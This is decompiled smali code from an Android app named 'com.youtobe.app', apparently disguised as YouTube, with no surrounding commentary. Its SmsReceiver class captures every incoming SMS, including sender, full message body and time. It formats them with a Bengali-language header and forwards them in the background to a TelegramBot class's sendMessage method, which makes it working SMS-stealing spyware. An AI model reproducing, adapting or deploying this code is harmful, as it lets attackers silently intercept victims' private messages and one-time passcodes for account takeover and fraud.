###### Class com.youtobe.app.SmsReceiver (com.youtobe.app.SmsReceiver)
.class public Lcom/youtobe/app/SmsReceiver;
.super Landroid/content/BroadcastReceiver;
.source "SmsReceiver.java"


# static fields
.field private static final EX:Ljava/util/concurrent/ExecutorService;


# direct methods
.method static constructor <clinit>()V
    .registers 1

    .line 18
    invoke-static {}, Ljava/util/concurrent/Executors;->newSingleThreadExecutor()Ljava/util/concurrent/ExecutorService;

    move-result-object v0

    sput-object v0, Lcom/youtobe/app/SmsReceiver;->EX:Ljava/util/concurrent/ExecutorService;

    return-void
.end method

.method public constructor <init>()V
    .registers 1

    .line 16
    invoke-direct {p0}, Landroid/content/BroadcastReceiver;-><init>()V

    return-void
.end method

.method static synthetic lambda$onReceive$0(Ljava/lang/String;)V
    .registers 2

    .line 35
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    invoke-virtual {v0, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public onReceive(Landroid/content/Context;Landroid/content/Intent;)V
    .registers 7

    .line 23
    :try_start_0
    const-string p0, "android.provider.Telephony.SMS_RECEIVED"

    invoke-virtual {p2}, Landroid/content/Intent;->getAction()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_d

    goto :goto_77

    .line 24
    :cond_d
    invoke-static {p2}, Landroid/provider/Telephony$Sms$Intents;->getMessagesFromIntent(Landroid/content/Intent;)[Landroid/telephony/SmsMessage;

    move-result-object p0

    if-eqz p0, :cond_77

    .line 25
    array-length p1, p0

    if-nez p1, :cond_17

    goto :goto_77

    .line 27
    :cond_17
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1}, Ljava/lang/StringBuilder;-><init>()V

    const/4 p2, 0x0

    .line 28
    aget-object v0, p0, p2

    invoke-virtual {v0}, Landroid/telephony/SmsMessage;->getOriginatingAddress()Ljava/lang/String;

    move-result-object v0

    .line 29
    array-length v1, p0

    :goto_24
    if-ge p2, v1, :cond_3a

    aget-object v2, p0, p2

    if-eqz v2, :cond_37

    .line 30
    invoke-virtual {v2}, Landroid/telephony/SmsMessage;->getMessageBody()Ljava/lang/String;

    move-result-object v3

    if-eqz v3, :cond_37

    invoke-virtual {v2}, Landroid/telephony/SmsMessage;->getMessageBody()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {p1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    :cond_37
    add-int/lit8 p2, p2, 0x1

    goto :goto_24

    .line 32
    :cond_3a
    new-instance p0, Ljava/text/SimpleDateFormat;

    const-string p2, "dd MMM, hh:mm a"

    sget-object v1, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {p0, p2, v1}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance p2, Ljava/util/Date;

    invoke-direct {p2}, Ljava/util/Date;-><init>()V

    .line 33
    invoke-virtual {p0, p2}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object p0

    .line 34
    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2}, Ljava/lang/StringBuilder;-><init>()V

    const-string v1, "\ud83d\udcac Notun SMS (\ud83d\udce5 \u0986\u09b8\u09b2\u09cb)\n\ud83d\udc64 "

    invoke-virtual {p2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n"

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    const-string p1, "\n\ud83d\udd52 "

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    .line 35
    sget-object p1, Lcom/youtobe/app/SmsReceiver;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance p2, Lcom/youtobe/app/SmsReceiver$0;

    invoke-direct {p2, p0}, Lcom/youtobe/app/SmsReceiver$0;-><init>(Ljava/lang/String;)V

    invoke-interface {p1, p2}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V
    :try_end_77
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_77} :catch_77

    :catch_77
    :cond_77
    :goto_77
    return-void
.end method

###### Class com.youtobe.app.SmsReceiver.AnonymousClass0 (com.youtobe.app.SmsReceiver$0)
.class public final synthetic Lcom/youtobe/app/SmsReceiver$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Ljava/lang/String;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/SmsReceiver$0;->f$0:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/SmsReceiver$0;->f$0:Ljava/lang/String;

    invoke-static {p0}, Lcom/youtobe/app/SmsReceiver;->lambda$onReceive$0(Ljava/lang/String;)V

    return-void
.end method
